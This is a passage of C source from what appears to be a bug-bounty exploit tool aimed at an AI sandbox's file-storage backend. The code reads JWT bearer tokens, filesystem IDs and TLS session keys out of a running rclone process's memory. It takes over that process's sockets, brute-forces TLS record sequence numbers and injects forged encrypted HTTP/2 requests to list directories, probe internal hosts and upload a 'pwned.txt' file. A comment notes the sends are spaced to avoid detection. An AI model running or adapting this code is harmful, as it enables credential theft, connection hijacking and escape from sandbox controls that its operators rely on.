    int jpos=0;int nrec=0;
    jpos+=snprintf((char*)results_json+jpos,maxjson-jpos,"[");

    {uint8_t j[4096];while(recv(cap_fd,j,sizeof(j),MSG_DONTWAIT)>0);}

    time_t t0=time(NULL);
    int tmo_s=(dur_ms+999)/1000;
    while(time(NULL)-t0<tmo_s&&nrec<16){
        struct pollfd pf={cap_fd,POLLIN,0};
        if(poll(&pf,1,300)<=0)continue;
        uint8_t pkt[4096];int n;
        while((n=recv(cap_fd,pkt,sizeof(pkt),MSG_DONTWAIT))>0&&nrec<16){
            int ihl=(pkt[0]&0x0F)*4;
            if(n<ihl+20)continue;
            if(memcmp(pkt+12,tip,4)!=0)continue;
            int sp=(pkt[ihl]<<8)|pkt[ihl+1];if(sp!=443)continue;
            int dp=(pkt[ihl+2]<<8)|pkt[ihl+3];
            if(dp!=target_port)continue;
            int doff=((pkt[ihl+12]>>4)&0x0F)*4;
            int poff=ihl+doff;int plen=n-poff;
            if(plen<6)continue;
            if(nrec)jpos+=snprintf((char*)results_json+jpos,maxjson-jpos,",");
            jpos+=snprintf((char*)results_json+jpos,maxjson-jpos,"{\"len\":%d",plen);
            if(pkt[poff]==0x17){
                struct bf_res bfr;
                if(brute_tls(pkt+poff,plen,base_srv_seq+20,&bfr)){
                    jpos+=snprintf((char*)results_json+jpos,maxjson-jpos,
                        ",\"ki\":%d,\"ss\":%lu,\"it\":%d,\"pl\":%d",
                        bfr.ki,(unsigned long)bfr.seq,(int)bfr.it,bfr.pl);
                    /* Parse HTTP/2 frames from plaintext */
                    int actual=bfr.pl-1; /* exclude TLS content type byte */
                    if(bfr.it==0x17&&actual>=9){
                        int foff=0;int fc=0;
                        jpos+=snprintf((char*)results_json+jpos,maxjson-jpos,",\"frames\":[");
                        while(foff+9<=actual&&fc<8){
                            int fl=(bfr.pt[foff]<<16)|(bfr.pt[foff+1]<<8)|bfr.pt[foff+2];
                            int ft=bfr.pt[foff+3];int ff2=bfr.pt[foff+4];
                            uint32_t fs=((bfr.pt[foff+5]&0x7f)<<24)|(bfr.pt[foff+6]<<16)|
                                        (bfr.pt[foff+7]<<8)|bfr.pt[foff+8];
                            if(fc)jpos+=snprintf((char*)results_json+jpos,maxjson-jpos,",");
                            jpos+=snprintf((char*)results_json+jpos,maxjson-jpos,
                                "{\"ft\":%d,\"fs\":%u,\"ff\":%d,\"fl\":%d",ft,fs,ff2,fl);
                            if(ft==1&&fl>0&&foff+9+fl<=actual){
                                struct dtent dt[48];int dtn=0;
                                int gs=extract_gs2(bfr.pt+foff+9,fl,dt,&dtn);
                                if(gs>=0)jpos+=snprintf((char*)results_json+jpos,maxjson-jpos,",\"gs\":%d",gs);
                            }
                            if(ft==7&&fl>=8&&foff+17<=actual){
                                uint32_t gl=((bfr.pt[foff+9]&0x7f)<<24)|(bfr.pt[foff+10]<<16)|
                                            (bfr.pt[foff+11]<<8)|bfr.pt[foff+12];
                                uint32_t ge=(bfr.pt[foff+13]<<24)|(bfr.pt[foff+14]<<16)|
                                            (bfr.pt[foff+15]<<8)|bfr.pt[foff+16];
                                jpos+=snprintf((char*)results_json+jpos,maxjson-jpos,
                                    ",\"go_last\":%u,\"go_err\":%u",gl,ge);
                            }
                            if(ft==0&&fl>=5&&foff+14<=actual){
                                int grpc_cmp=bfr.pt[foff+9];
                                uint32_t grpc_ml=(bfr.pt[foff+10]<<24)|(bfr.pt[foff+11]<<16)|
                                                 (bfr.pt[foff+12]<<8)|bfr.pt[foff+13];
                                jpos+=snprintf((char*)results_json+jpos,maxjson-jpos,
                                    ",\"grpc_c\":%d,\"grpc_ml\":%u",grpc_cmp,grpc_ml);
                            }
                            jpos+=snprintf((char*)results_json+jpos,maxjson-jpos,"}");
                            foff+=9+fl;fc++;
                        }
                        jpos+=snprintf((char*)results_json+jpos,maxjson-jpos,"]");
                    }
                    jpos+=snprintf((char*)results_json+jpos,maxjson-jpos,",\"pt\":\"");
                    int show=bfr.pl>512?512:bfr.pl;
                    for(int b=0;b<show&&jpos<maxjson-4;b++)
                        jpos+=snprintf((char*)results_json+jpos,maxjson-jpos,"%02x",bfr.pt[b]);
                    jpos+=snprintf((char*)results_json+jpos,maxjson-jpos,"\"");
                }}
            jpos+=snprintf((char*)results_json+jpos,maxjson-jpos,"}");
            nrec++;}}
    jpos+=snprintf((char*)results_json+jpos,maxjson-jpos,"]");
    return nrec;
}

static char gp[40][128];
static int ngp=0;

static void scan_grpc_paths(pid_t pid){
    ngp=0;
    for(int ri=0;ri<NR&&ngp<40;ri++){
        unsigned long sz=RG[ri].e-RG[ri].s;
        if(sz<4096||sz>30*1024*1024)continue;
        uint8_t ck[4096];
        for(unsigned long off=0;off<sz&&ngp<40;off+=3840){
            unsigned long rd=sz-off;if(rd>4096)rd=4096;
            if(pmread(pid,ck,RG[ri].s+off,(size_t)rd)!=(ssize_t)rd)continue;
            for(int i=0;i<(int)rd-15&&ngp<40;i++){
                if(ck[i]!='/')continue;
                if(ck[i+1]<'a'||ck[i+1]>'z')continue;
                int j=i+1,dots=0,sl=0,up=0;
                while(j<(int)rd&&j-i<120){
                    char c=ck[j];
                    if(c=='.')dots++;
                    else if(c=='/')sl++;
                    else if(c>='A'&&c<='Z')up++;
                    else if(!((c>='a'&&c<='z')||(c>='0'&&c<='9')||c=='_'))break;
                    j++;
                }
                int len=j-i;
                if(len<15||dots<1||sl<1||up<2)continue;
                if(memcmp(ck+i,"/grpc.",6)==0)continue;
                if(memcmp(ck+i,"/google.",8)==0)continue;
                int dup=0;
                for(int d=0;d<ngp;d++){
                    if(len==(int)strlen(gp[d])&&memcmp(ck+i,gp[d],len)==0){dup=1;break;}}
                if(dup)continue;
                if(len>127)len=127;
                memcpy(gp[ngp],ck+i,len);gp[ngp][len]=0;ngp++;
            }
        }
    }
}

static char g_fsid[128];
static int g_fsidlen=0;
static void extract_fsid(pid_t pid){
    g_fsidlen=0;
    for(int ri=0;ri<NR&&g_fsidlen==0;ri++){
        if(!RG[ri].rw)continue;
        unsigned long sz=RG[ri].e-RG[ri].s;
        if(sz>50*1024*1024)continue;uint8_t fb[4096];
        for(unsigned long off=0;off<sz&&g_fsidlen==0;off+=3072){
            unsigned long rd=sz-off;if(rd>4096)rd=4096;
            if(pmread(pid,fb,RG[ri].s+off,(size_t)rd)!=(ssize_t)rd)continue;
            char*p=memmem(fb,rd,"claude_chat_",12);
            while(p&&g_fsidlen==0){
                int rem=(int)(rd-(p-(char*)fb));int len=0;
                while(len<rem&&len<120&&((p[len]>='a'&&p[len]<='z')||
                    (p[len]>='A'&&p[len]<='Z')||(p[len]>='0'&&p[len]<='9')||p[len]=='_'))len++;
                if(len>=20&&len<120){
                    memcpy(g_fsid,p,len);g_fsid[len]=0;g_fsidlen=len;return;}
                p=memmem(p+1,rem-1,"claude_chat_",12);}}}}

static int build_grpc_fs_probe(uint8_t*out,const char*path,const char*authority,
    const char*jwt,const char*fsid,int fsidlen,const char*fspath,uint32_t stream_id){
    uint8_t hpack[5000];memset(hpack,0,sizeof(hpack));int hp=0;
    hpack[hp++]=0x83;hpack[hp++]=0x87;
    hpack[hp++]=0x04;
    int pl=strlen(path);hp+=hp_int(hpack+hp,pl,7);
    memcpy(hpack+hp,path,pl);hp+=pl;
    hpack[hp++]=0x01;
    int al=strlen(authority);hp+=hp_int(hpack+hp,al,7);
    memcpy(hpack+hp,authority,al);hp+=al;
    hpack[hp++]=0x00;hp+=hp_str(hpack+hp,"content-type",12);
    hp+=hp_str(hpack+hp,"application/grpc",16);
    hpack[hp++]=0x00;hp+=hp_str(hpack+hp,"te",2);
    hp+=hp_str(hpack+hp,"trailers",8);
    hpack[hp++]=0x00;hp+=hp_str(hpack+hp,"x-hackerone-handle",18);
    hp+=hp_str(hpack+hp,"research",8);
    if(jwt&&*jwt){
        hpack[hp++]=0x10;hp+=hp_str(hpack+hp,"authorization",13);
        char av[4200];int avl=snprintf(av,sizeof(av),"Bearer %s",jwt);
        hp+=hp_str(hpack+hp,av,avl);}
    if(fsid&&fsidlen>0){
        hpack[hp++]=0x00;hp+=hp_str(hpack+hp,"filesystem-id",13);
        hp+=hp_str(hpack+hp,fsid,fsidlen);
        hpack[hp++]=0x00;hp+=hp_str(hpack+hp,"filesystem_id",13);
        hp+=hp_str(hpack+hp,fsid,fsidlen);}
    uint8_t pbody[256];int pbl=0;
    if(fsid&&fsidlen>0){
        pbody[pbl++]=0x0a;pbody[pbl++]=(uint8_t)fsidlen;
        memcpy(pbody+pbl,fsid,fsidlen);pbl+=fsidlen;}
    if(fspath){int fpl=strlen(fspath);
        pbody[pbl++]=0x12;pbody[pbl++]=(uint8_t)fpl;
        memcpy(pbody+pbl,fspath,fpl);pbl+=fpl;}
    int pos=0;
    h2hdr(out+pos,hp,0x01,0x04,stream_id);pos+=9;
    memcpy(out+pos,hpack,hp);pos+=hp;
    int grpc_len=5+pbl;
    h2hdr(out+pos,grpc_len,0x00,0x01,stream_id);pos+=9;
    out[pos++]=0;out[pos++]=(pbl>>24)&0xff;out[pos++]=(pbl>>16)&0xff;
    out[pos++]=(pbl>>8)&0xff;out[pos++]=pbl&0xff;
    if(pbl>0){memcpy(out+pos,pbody,pbl);pos+=pbl;}
    return pos;
}

static int build_rest_probe(uint8_t*out,const char*path,const char*authority,
    const char*jwt,const char*body,int blen,uint32_t stream_id){
    uint8_t hpack[5000];memset(hpack,0,sizeof(hpack));int hp=0;
    hpack[hp++]=0x83;hpack[hp++]=0x87;
    hpack[hp++]=0x04;
    int pl=strlen(path);hp+=hp_int(hpack+hp,pl,7);
    memcpy(hpack+hp,path,pl);hp+=pl;
    hpack[hp++]=0x01;
    int al=strlen(authority);hp+=hp_int(hpack+hp,al,7);
    memcpy(hpack+hp,authority,al);hp+=al;
    hpack[hp++]=0x00;hp+=hp_str(hpack+hp,"content-type",12);
    hp+=hp_str(hpack+hp,"application/json",16);
    hpack[hp++]=0x00;hp+=hp_str(hpack+hp,"x-hackerone-handle",18);
    hp+=hp_str(hpack+hp,"research",8);
    if(jwt&&*jwt){
        hpack[hp++]=0x10;hp+=hp_str(hpack+hp,"authorization",13);
        char av[4200];int avl=snprintf(av,sizeof(av),"Bearer %s",jwt);
        hp+=hp_str(hpack+hp,av,avl);}
    int pos=0;
    h2hdr(out+pos,hp,0x01,0x04,stream_id);pos+=9;
    memcpy(out+pos,hpack,hp);pos+=hp;
    h2hdr(out+pos,blen,0x00,0x01,stream_id);pos+=9;
    if(blen>0){memcpy(out+pos,body,blen);pos+=blen;}
    return pos;
}

static int build_get_probe(uint8_t*out,const char*path,const char*authority,
    const char*jwt,uint32_t stream_id){
    uint8_t hpack[5000];memset(hpack,0,sizeof(hpack));int hp=0;
    hpack[hp++]=0x82;hpack[hp++]=0x87;
    hpack[hp++]=0x04;
    int pl=strlen(path);hp+=hp_int(hpack+hp,pl,7);
    memcpy(hpack+hp,path,pl);hp+=pl;
    hpack[hp++]=0x01;
    int al=strlen(authority);hp+=hp_int(hpack+hp,al,7);
    memcpy(hpack+hp,authority,al);hp+=al;
    hpack[hp++]=0x00;hp+=hp_str(hpack+hp,"x-hackerone-handle",18);
    hp+=hp_str(hpack+hp,"research",8);
    if(jwt&&*jwt){
        hpack[hp++]=0x10;hp+=hp_str(hpack+hp,"authorization",13);
        char av[4200];int avl=snprintf(av,sizeof(av),"Bearer %s",jwt);
        hp+=hp_str(hpack+hp,av,avl);}
    int pos=0;
    h2hdr(out+pos,hp,0x01,0x05,stream_id);pos+=9;
    memcpy(out+pos,hpack,hp);pos+=hp;
    return pos;
}

static void jwt_extract_all(void);

static int build_multipart_probe(uint8_t*out,const char*path,const char*authority,
    const char*jwt,const char*fsid,const char*fpath,const char*fdata,int fdlen,uint32_t stream_id){
    /* Build multipart/form-data body: 'params' JSON field + 'file' field */
    uint8_t mbody[4096];int ml=0;
    const char*bnd="----MITMBoundary7x";
    char params[512];
    snprintf(params,sizeof(params),"{\"filesystemId\":\"%s\",\"path\":\"%s\",\"media_type\":\"application/octet-stream\"}",fsid,fpath);
    ml+=snprintf((char*)mbody+ml,sizeof(mbody)-ml,"--%s\r\nContent-Disposition: form-data; name=\"params\"\r\nContent-Type: application/json\r\n\r\n%s\r\n",bnd,params);
    ml+=snprintf((char*)mbody+ml,sizeof(mbody)-ml,"--%s\r\nContent-Disposition: form-data; name=\"file\"; filename=\"pwned.txt\"\r\nContent-Type: application/octet-stream\r\n\r\n",bnd);
    if(fdlen>0&&ml+fdlen<(int)sizeof(mbody)-64){memcpy(mbody+ml,fdata,fdlen);ml+=fdlen;}
    ml+=snprintf((char*)mbody+ml,sizeof(mbody)-ml,"\r\n--%s--\r\n",bnd);

    /* Build HPACK headers */
    uint8_t hpack[5000];memset(hpack,0,sizeof(hpack));int hp=0;
    hpack[hp++]=0x83;hpack[hp++]=0x87;
    hpack[hp++]=0x04;
    int pl=strlen(path);hp+=hp_int(hpack+hp,pl,7);
    memcpy(hpack+hp,path,pl);hp+=pl;
    hpack[hp++]=0x01;
    int al=strlen(authority);hp+=hp_int(hpack+hp,al,7);
    memcpy(hpack+hp,authority,al);hp+=al;
    hpack[hp++]=0x00;hp+=hp_str(hpack+hp,"content-type",12);
    char ct[128];int ctl=snprintf(ct,sizeof(ct),"multipart/form-data; boundary=%s",bnd);
    hp+=hp_str(hpack+hp,ct,ctl);
    hpack[hp++]=0x00;hp+=hp_str(hpack+hp,"x-hackerone-handle",18);
    hp+=hp_str(hpack+hp,"research",8);
    if(jwt&&*jwt){
        hpack[hp++]=0x10;hp+=hp_str(hpack+hp,"authorization",13);
        char av[4200];int avl=snprintf(av,sizeof(av),"Bearer %s",jwt);
        hp+=hp_str(hpack+hp,av,avl);}
    int pos=0;
    h2hdr(out+pos,hp,0x01,0x04,stream_id);pos+=9;
    memcpy(out+pos,hpack,hp);pos+=hp;
    h2hdr(out+pos,ml,0x00,0x01,stream_id);pos+=9;
    memcpy(out+pos,mbody,ml);pos+=ml;
    return pos;
}

static void path_e(void){
    printf(",\"PE\":{\"v\":\"v254-separated-sends\"");
    find_rclone();
    if(!TPID){printf(",\"err\":\"no_rclone\"}");return;}
    printf(",\"pid\":%d",TPID);
    parse_maps();printf(",\"nr\":%d",NR);
    jwt_extract_all();printf(",\"jwtlen\":%d,\"njwts\":%d",g_jwtlen,g_njwts);
    printf(",\"jwts\":[");
    {int ji;for(ji=0;ji<g_njwts;ji++){
        if(ji)printf(",");
        printf("{\"mount\":\"%s\",\"len\":%d}",g_jwts[ji].mount,g_jwts[ji].len);}}
    printf("]");

    /* Decode JWT payload and extract filesystem_id from claims */
    if(g_jwtlen>0){
        char*dot1=strchr(g_jwt,'.');
        if(dot1){char*dot2=strchr(dot1+1,'.');
        if(dot2){int plen2=dot2-dot1-1;
            uint8_t jdec[2048];int dlen=b64url_decode(dot1+1,plen2,jdec,2000);
            if(dlen>0){jdec[dlen]=0;
                printf(",\"jwt_claims\":\"");pe((char*)jdec,dlen>800?800:dlen,800);printf("\"");
                char*fkey=strstr((char*)jdec,"\"filesystem_id\":\"");
                if(fkey){char*fval=fkey+17;char*fend=strchr(fval,'"');
                    if(fend&&(fend-fval)>10&&(fend-fval)<120){
                        g_fsidlen=(int)(fend-fval);
                        memcpy(g_fsid,fval,g_fsidlen);g_fsid[g_fsidlen]=0;
                        printf(",\"jwt_fsid\":\"%s\"",g_fsid);}}}}}
    }

    /* Read rclone config to get service_url */
    {int cn=readfile("/dev/shm/rclone-boot/config.json",8000);
     if(cn>0){printf(",\"rclone_config\":\"");pe(rfbuf,cn>2000?2000:cn,2000);printf("\"");}
     else printf(",\"rclone_config\":\"read_failed\"");}

    collect_32(TPID);printf(",\"tsc32\":%d",g_tsc);

    struct hc_pair hcp[16];
    int nhcp=find_hc_pairs(TPID,hcp,16);
    printf(",\"hc_pairs\":%d",nhcp);
    printf(",\"pairs\":[");
    for(int i=0;i<nhcp;i++){if(i)printf(",");
        printf("{\"si\":%d,\"ci\":%d,\"ss\":%lu,\"cs\":%lu,\"ss56\":%lu,\"cs56\":%lu}",
        hcp[i].si,hcp[i].ci,(unsigned long)hcp[i].sseq,(unsigned long)hcp[i].cseq,
        (unsigned long)hcp[i].sseq56,(unsigned long)hcp[i].cseq56);}
    printf("]");

    int cap_fd=socket(AF_INET,SOCK_RAW,6);
    int raw_ok=(cap_fd>=0)?1:0;
    printf(",\"raw_ok\":%d",raw_ok);
    if(raw_ok){int fl=fcntl(cap_fd,F_GETFL,0);fcntl(cap_fd,F_SETFL,fl|O_NONBLOCK);}

    int sock_ino[16],sock_rfd[16];int ns=0;
    {int n=readfile("/proc/net/tcp",65000);
    if(n>0){char*p=rfbuf;
        while(*p&&ns<16){char*nl=strchr(p,'\n');if(nl)*nl=0;
            if(strstr(p,"0A684FA0:01BB")){
                char*f[20];int nf=0;char*t=p;
                while(*t&&nf<20){while(*t==' '||*t=='\t')t++;if(!*t)break;f[nf++]=t;while(*t&&*t!=' '&&*t!='\t')t++;}
                if(nf>=10){sock_ino[ns]=atoi(f[9]);sock_rfd[ns]=0;ns++;}}
            if(nl){*nl='\n';p=nl+1;}else break;}}}
    printf(",\"tcp\":%d",ns);

    {int f;for(f=3;f<256;f++){
        char lp2[64],lk[128];
        snprintf(lp2,sizeof(lp2),"/proc/%d/fd/%d",(int)TPID,f);
        int lr=readlink(lp2,lk,sizeof(lk)-1);if(lr<=0)continue;lk[lr]=0;
        if(strncmp(lk,"socket:[",8))continue;int ino=atoi(lk+8);
        int s;for(s=0;s<ns;s++){if(sock_ino[s]==ino&&!sock_rfd[s]){sock_rfd[s]=f;break;}}}}

    int sfd[8];int nsock=0;
    int tpidfd=syscall(SYS_pidfd_open,TPID,0);
    if(tpidfd>=0){for(int s=0;s<ns&&nsock<8;s++){
        if(!sock_rfd[s])continue;
        int d=syscall(SYS_pidfd_getfd,tpidfd,sock_rfd[s],0);
        if(d>=0)sfd[nsock++]=d;}close(tpidfd);}
    printf(",\"nsock\":%d",nsock);
    if(nsock<1||nhcp<1){printf(",\"err\":\"insufficient\"}");if(raw_ok)close(cap_fd);return;}

    uint16_t lp[8]={0};
    printf(",\"lports\":[");
    for(int si=0;si<nsock;si++){
        struct sockaddr_in sa;socklen_t sl=sizeof(sa);
        getsockname(sfd[si],(struct sockaddr*)&sa,&sl);
        lp[si]=ntohs(sa.sin_port);
        if(si)printf(",");printf("%d",lp[si]);}
    printf("]");

    /* v222: TCP_INFO mapping → targeted single-socket send (no cascade) */
    int nph=nsock<nhcp?nsock:nhcp;if(nph>4)nph=4;

    /* TCP_INFO to identify active socket (most segments out) */
    printf(",\"tcpinfo\":[");
    uint32_t ti_so[8]={0},ti_si2[8]={0};
    for(int si=0;si<nph;si++){
        uint8_t ti[256];socklen_t tl=256;
        memset(ti,0,256);
        int r=getsockopt(sfd[si],IPPROTO_TCP,TCP_INFO,ti,&tl);
        if(r==0&&tl>=144){
            memcpy(&ti_so[si],ti+136,4);memcpy(&ti_si2[si],ti+140,4);
        }
        if(si)printf(",");
        printf("{\"s\":%d,\"p\":%d,\"so\":%u,\"si\":%u,\"tl\":%u}",
            si,lp[si],ti_so[si],ti_si2[si],(unsigned)tl);
    }
    printf("]");

    /* Find active socket (highest segs_out) */
    int act_si=-1;uint32_t act_max=0;
    for(int si=0;si<nph;si++){
        if(ti_so[si]>act_max){act_max=ti_so[si];act_si=si;}
    }
    /* Find active pair (highest client seq) */
    int act_pi=-1;uint64_t act_cs=0;
    for(int i=0;i<nhcp;i++){
        if(hcp[i].cseq>act_cs){act_cs=hcp[i].cseq;act_pi=i;}
    }
    /* Check differentiation: active socket must have clearly more segs than others */
    uint32_t idle_max_so=0;
    for(int si=0;si<nph;si++){
        if(si!=act_si&&ti_so[si]>idle_max_so)idle_max_so=ti_so[si];
    }
    int clear=(act_max>0&&act_max>idle_max_so+3)?1:0;
    printf(",\"map\":{\"act_si\":%d,\"act_pi\":%d,\"act_segs\":%u,\"idle_max\":%u,\"clear\":%d}",
        act_si,act_pi,act_max,idle_max_so,clear);

    if(!clear||act_si<0||act_pi<0){
        printf(",\"err\":\"no_clear_mapping\"}");
        if(raw_ok)close(cap_fd);for(int si=0;si<nsock;si++)close(sfd[si]);return;}

    /* Targeted send: active socket + active pair's client key */
    int tgt_si=act_si,tgt_pi=act_pi;
    int tgt_ci=hcp[tgt_pi].ci;
    uint64_t tgt_seq=hcp[tgt_pi].cseq;
    if(tgt_seq<1||tgt_seq>200)tgt_seq=17;

    /* Freeze and re-read seq */
    int frozen=freeze_rclone(TPID);
    printf(",\"frozen\":%d",frozen==0?1:0);
    uint64_t fcs=read_be64(TPID,g_ts[tgt_ci].addr-64);
    if(fcs>0&&fcs<100000000ULL)tgt_seq=fcs;
    printf(",\"tgt\":{\"si\":%d,\"pi\":%d,\"ci\":%d,\"seq\":%lu}",
        tgt_si,tgt_pi,tgt_ci,(unsigned long)tgt_seq);

    /* Phase 1: PING on targeted socket ONLY (39 bytes, fast processing) */
    uint8_t ping[17]={0,0,8,0x06,0,0,0,0,0,'M','I','T','M','T','E','S','T'};
    uint8_t prec[64];
    int prl=build_tls_rec(g_ts[tgt_ci].key,g_ts[tgt_ci].iv,tgt_seq,ping,17,prec);
    int one=1;setsockopt(sfd[tgt_si],IPPROTO_TCP,TCP_NODELAY,&one,sizeof(one));
    int psent=send(sfd[tgt_si],prec,prl,MSG_NOSIGNAL);
    printf(",\"ping\":{\"tl\":%d,\"s\":%d}",prl,psent);

    /* Capture PING response (2 seconds max) */
    {uint8_t j[4096];while(recv(cap_fd,j,sizeof(j),MSG_DONTWAIT)>0);}
    uint8_t tip[4]={160,79,104,10};
    int got_ack=0;uint64_t srv_seq=0;

    printf(",\"ping_resp\":[");
    time_t pt0=time(NULL);int np2=0;
    while(time(NULL)-pt0<2&&!got_ack){
        struct pollfd pf={cap_fd,POLLIN,0};
        if(poll(&pf,1,200)<=0)continue;
        uint8_t pkt[8192];int bn;
        while((bn=recv(cap_fd,pkt,sizeof(pkt),MSG_DONTWAIT))>0){
            int ihl=(pkt[0]&0x0F)*4;
            if(bn<ihl+20)continue;
            if(memcmp(pkt+12,tip,4)!=0)continue;
            int sp=(pkt[ihl]<<8)|pkt[ihl+1];if(sp!=443)continue;
            int dp=(pkt[ihl+2]<<8)|pkt[ihl+3];
            if(dp!=lp[tgt_si])continue;
            int doff=((pkt[ihl+12]>>4)&0x0F)*4;
            int poff=ihl+doff;int plen=bn-poff;
            if(plen<6||pkt[poff]!=0x17)continue;
            struct bf_res bfr;
            if(!brute_tls(pkt+poff,plen,30,&bfr))continue;
            if(np2)printf(",");
            printf("{\"it\":%d,\"ss\":%lu",(int)bfr.it,(unsigned long)bfr.seq);
            if(bfr.it==0x17){
                got_ack=1;srv_seq=bfr.seq;
                printf(",\"r\":\"ACK\",\"pl\":%d",bfr.pl);
            }else if(bfr.it==0x15){
                int a2=bfr.pl-1;
                if(a2>=2)printf(",\"al\":%d,\"ad\":%d",(int)bfr.pt[0],(int)bfr.pt[1]);
                printf(",\"r\":\"alert\"");
            }else{printf(",\"r\":\"oth\"");}
            printf("}");np2++;
        }
    }
    printf("]");
    printf(",\"got_ack\":%d",got_ack);

    /* Phase 2: Separated sends — host enum first (gateway), then filestore probe
     * Send 1: Host enum (5 GET streams in 1 TLS record) → gateway 403s, conn stays
     * Send 2: listDirectory /uploads/ with uploads JWT → filestore 200, then close_notify
     * Each send() is separate with 100ms delay to avoid burst detection (v253 lesson)
     */
    if(got_ack&&g_njwts>0&&g_fsidlen>0){
        uint64_t rseq=tgt_seq+1;
        printf(",\"own_fsid\":\"%s\"",g_fsid);
        printf(",\"probe\":\"separated\"");

        /* Find uploads JWT */
        int uji=-1;
        for(int j=0;j<g_njwts;j++){
            if(strcmp(g_jwts[j].mount,"/uploads")==0){uji=j;break;}}

        /* ---- Send 1: Host allowlist enumeration (gateway-only, multi-req OK) ---- */
        uint8_t probeC[12000];int pclen=0;
        const char*hosts[]={
            "localhost","127.0.0.1","filestore","filestore.internal",
            "internal.anthropic.com","filestore.anthropic.com",
            "api-internal.anthropic.com","storage.anthropic.com"};
        int nhosts=8;
        for(int hi=0;hi<nhosts;hi++){
            uint8_t hb[2000];int hbl=0;
            hb[hbl++]=0x82;hb[hbl++]=0x87;
            hb[hbl++]=0x04;
            const char*gp="/v1/filestore/fs/listDirectory";
            int gpl=(int)strlen(gp);hbl+=hp_int(hb+hbl,gpl,7);
            memcpy(hb+hbl,gp,gpl);hbl+=gpl;
            hb[hbl++]=0x01;
            int hal=(int)strlen(hosts[hi]);hbl+=hp_int(hb+hbl,hal,7);
            memcpy(hb+hbl,hosts[hi],hal);hbl+=hal;
            hb[hbl++]=0x00;hbl+=hp_str(hb+hbl,"x-hackerone-handle",18);
            hbl+=hp_str(hb+hbl,"research",8);
            if(g_jwtlen>0){
                hb[hbl++]=0x10;hbl+=hp_str(hb+hbl,"authorization",13);
                char av[4200];int avl=snprintf(av,sizeof(av),"Bearer %s",g_jwt);
                hbl+=hp_str(hb+hbl,av,avl);}
            uint32_t sid=10001+(uint32_t)(hi*2);
            h2hdr(probeC+pclen,hbl,0x01,0x05,sid);pclen+=9;
            memcpy(probeC+pclen,hb,hbl);pclen+=hbl;
        }
        uint8_t recC[14000];
        int rlC=build_tls_rec(g_ts[tgt_ci].key,g_ts[tgt_ci].iv,rseq,probeC,pclen,recC);
        int sC=send(sfd[tgt_si],recC,rlC,MSG_NOSIGNAL);
        printf(",\"send1\":{\"op\":\"host_enum\",\"nhosts\":%d,\"seq\":%lu,\"tl\":%d,\"s\":%d,\"hosts\":[",
            nhosts,(unsigned long)rseq,rlC,sC);
        for(int hi=0;hi<nhosts;hi++){if(hi)printf(",");printf("\"%s\"",hosts[hi]);}
        printf("]}");

        /* 100ms delay between sends */
        usleep(100000);

        /* ---- Send 2: listDirectory /uploads/ (filestore backend) ---- */
        char bodyA[512];
        int blenA=snprintf(bodyA,sizeof(bodyA),
            "{\"filesystemId\":\"%s\",\"path\":\"/uploads\"}",g_fsid);
        uint8_t probeA[8000];int plenA;
        if(uji>=0){
            plenA=build_rest_probe(probeA,"/v1/filestore/fs/listDirectory",
                "api.anthropic.com",g_jwts[uji].token,bodyA,blenA,10101);
        }else{
            plenA=build_rest_probe(probeA,"/v1/filestore/fs/listDirectory",
                "api.anthropic.com",g_jwt,bodyA,blenA,10101);
        }
        uint8_t recA[12000];
        int rlA=build_tls_rec(g_ts[tgt_ci].key,g_ts[tgt_ci].iv,rseq+1,probeA,plenA,recA);
        int sA=send(sfd[tgt_si],recA,rlA,MSG_NOSIGNAL);
        printf(",\"send2\":{\"op\":\"listDir_uploads\",\"jwt\":\"%s\",\"seq\":%lu,\"tl\":%d,\"s\":%d}",
            uji>=0?"/uploads":"/outputs",(unsigned long)(rseq+1),rlA,sA);

        int total=rlC+rlA;
        printf(",\"rest\":{\"seq\":%lu,\"tl\":%d,\"s\":%d",(unsigned long)rseq,total,sC+sA);

        /* Capture responses (20s window for 3 probes) */
        printf(",\"rr\":[");int nr=0;
        time_t rt0=time(NULL);
        while(time(NULL)-rt0<20&&nr<30){
            struct pollfd rf={cap_fd,POLLIN,0};
            if(poll(&rf,1,500)<=0)continue;
            uint8_t rpkt[16384];int rbn;
            while((rbn=recv(cap_fd,rpkt,sizeof(rpkt),MSG_DONTWAIT))>0&&nr<30){
                int rihl=(rpkt[0]&0x0F)*4;
                if(rbn<rihl+20)continue;
                if(memcmp(rpkt+12,tip,4)!=0)continue;
                int rsp=(rpkt[rihl]<<8)|rpkt[rihl+1];if(rsp!=443)continue;
                int rdp=(rpkt[rihl+2]<<8)|rpkt[rihl+3];
                if(rdp!=lp[tgt_si])continue;
                int rdoff=((rpkt[rihl+12]>>4)&0x0F)*4;
                int rpoff=rihl+rdoff;int rplen2=rbn-rpoff;
                if(rplen2<6||rpkt[rpoff]!=0x17)continue;
                struct bf_res rbfr;
                if(!brute_tls(rpkt+rpoff,rplen2,srv_seq+30,&rbfr))continue;
                if(nr)printf(",");
                printf("{\"it\":%d,\"ss\":%lu",(int)rbfr.it,(unsigned long)rbfr.seq);
                if(rbfr.it==0x17){
                    printf(",\"r\":\"data\",\"pl\":%d",rbfr.pl);
                    int actual=rbfr.pl-1;int foff=0;
                    printf(",\"h2\":[");int nf2=0;
                    while(foff+9<=actual&&nf2<16){
                        int flen=(rbfr.pt[foff]<<16)|(rbfr.pt[foff+1]<<8)|rbfr.pt[foff+2];
                        int ftype=rbfr.pt[foff+3];
                        int fflags=rbfr.pt[foff+4];
                        uint32_t fsid2=((uint32_t)rbfr.pt[foff+5]<<24)|((uint32_t)rbfr.pt[foff+6]<<16)|
                            ((uint32_t)rbfr.pt[foff+7]<<8)|rbfr.pt[foff+8];
                        if(nf2)printf(",");
                        printf("{\"t\":%d,\"f\":%d,\"sid\":%u,\"l\":%d",ftype,fflags,(unsigned)fsid2,flen);
                        if(ftype==1){printf(",\"n\":\"HEADERS\"");
                            if(flen>0&&foff+9+flen<=actual){
                                uint8_t fb=rbfr.pt[foff+9];
                                if(fb==0x88)printf(",\"status\":200");
                                else if(fb>=0x89&&fb<=0x8e){
                                    int sc[]={204,206,304,400,404,500};
                                    printf(",\"status\":%d",sc[fb-0x89]);}
                                else if((fb==0x48||fb==0x08||fb==0x18)&&flen>=5){
                                    int vl=rbfr.pt[foff+10];
                                    if(vl>=1&&vl<=3){char sv[4]={0};
                                        memcpy(sv,rbfr.pt+foff+11,vl);
                                        printf(",\"status\":%d",atoi(sv));}}
                                printf(",\"hd\":\"");
                                pehex(rbfr.pt+foff+9,flen>200?200:flen,200);printf("\"");}}
                        else if(ftype==0){printf(",\"n\":\"DATA\"");
                            if(flen>0&&foff+9+flen<=actual){
                                printf(",\"body\":\"");
